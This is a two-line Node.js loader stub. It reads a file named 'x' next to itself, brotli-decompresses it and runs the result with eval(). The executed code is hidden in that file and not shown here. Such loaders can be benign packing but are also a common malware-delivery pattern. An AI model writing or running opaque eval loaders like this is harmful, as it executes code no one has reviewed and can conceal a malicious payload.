F=require("fs")
eval(''+require('zlib').brotliDecompressSync(F.readFileSync(__dirname+'/x')))
